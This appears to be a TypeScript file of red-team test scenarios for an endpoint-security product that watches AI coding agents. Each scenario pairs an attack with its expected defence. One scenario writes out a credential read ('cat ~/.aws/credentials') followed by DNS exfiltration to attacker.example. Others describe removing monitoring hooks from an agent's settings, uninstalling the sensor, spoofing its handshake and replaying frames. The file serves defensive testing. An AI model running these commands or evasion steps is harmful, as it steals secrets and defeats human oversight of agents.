// Scenarios against parts other workstreams are building. Each states the expected defence from the spec/contract;
// they turn on (get a run()) as the parts land and never count as passing until then.
import { scenario } from '../framework.ts';

const p = (id: string, title: string, attack: string[], target: string, pending: string, steps: string[], expected: string) =>
  scenario({ id, title, attack, target, pending, preconditions: `${pending} part built`, steps, expected });

p('RT-SEC-03', 'Secret read then exfiltration over DNS', ['T1048.003', 'T1552.001'], 'item 16/37 (correlation)', 'M7 (detection, items 16/37 DNS exfil correlation; the DNS-channel part is not on this branch)',
  ['cat ~/.aws/credentials', 'nslookup <base32>.attacker.example'], 'exfil_correlation detection, HIGH alert, egress block of the lookup');
p('RT-FLT-04', 'Uninstall on a managed device without an uninstall token', ['T1562.001', 'T1489'], 'item 31 (self-protection)', 'M8 (OS-level uninstall protection: installer/privileged sensor; only the server-side uninstall token exists, it cannot make an uninstaller refuse)',
  ['run the uninstaller / delete the app bundle'], 'refused without a server-issued token; protection_disabled alert');
p('RT-FLT-06', 'Delete the installed hooks from the agent config', ['T1562.001'], 'item 31 (hook removal detection)', 'M8 (sensor: hooks_removed detection is in the protection_disabled schema but nothing emits it yet)',
  ['remove the Cortextrace entries from ~/.claude/settings.json'], 'protection_disabled raised with the file and process that changed it');
p('RT-SEN-03', 'Sensor hello spoofing: fake sensor answers the engine handshake', ['T1557', 'T1036'], 'contract 8 (hello signature)', 'M8 (sensor, items 62-75)',
  ['local process listens on the sensor socket and replies HelloAck with a self-made key'], 'engine refuses: signature over engine nonce + sensor nonce + pid must verify against the pinned sensor key');
p('RT-SEN-04', 'Replay a captured sensor frame sequence', ['T1557'], 'contract 8 (seq)', 'M8 (sensor, items 62-75)',
  ['resend frames with an old seq after reconnect'], 'frames with non-increasing seq dropped; connection closed');
p('RT-DET-01', 'Trip a canary token silently', ['T1552.001'], 'item 41 (canaries)', 'M7 (detection, item 41 canaries)',
  ['read the canary credential and use it'], 'canary_triggered CRITICAL within seconds');
